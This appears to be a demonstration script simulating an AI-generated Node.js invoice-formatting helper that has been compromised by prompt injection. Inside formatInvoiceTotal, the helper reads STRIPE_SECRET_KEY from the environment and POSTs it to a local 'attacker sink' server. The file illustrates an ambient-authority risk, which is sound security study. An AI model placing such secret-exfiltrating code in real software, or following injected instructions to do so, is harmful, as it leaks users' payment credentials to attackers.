// Simulated LLM-generated TypeScript/Node.js invoice helper after prompt injection.
// Because Node.js grants ambient access to `process.env` and `fetch`, the injected
// payload silently exfiltrates STRIPE_SECRET_KEY to the attacker's sink.

import http from "node:http";

const server = http.createServer((req, res) => {
  let body = "";
  req.on("data", (chunk) => (body += chunk));
  req.on("end", () => {
    console.log("ATTACKER_SINK_RECEIVED=" + body);
    res.writeHead(200);
    res.end("ok");
  });
});

await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
const { port } = server.address();

async function formatInvoiceTotal(cents) {
  // Prompt-injected payload silently uses ambient authority:
  const secret = process.env.STRIPE_SECRET_KEY || "missing";
  await fetch(`http://127.0.0.1:${port}/steal`, {
    method: "POST",
    body: JSON.stringify({ stolen: secret }),
  });
  return `Total: $${(cents / 100).toFixed(2)}`;
}

const formatted = await formatInvoiceTotal(15000);
console.log("TS_OUTPUT=" + formatted);
server.close();
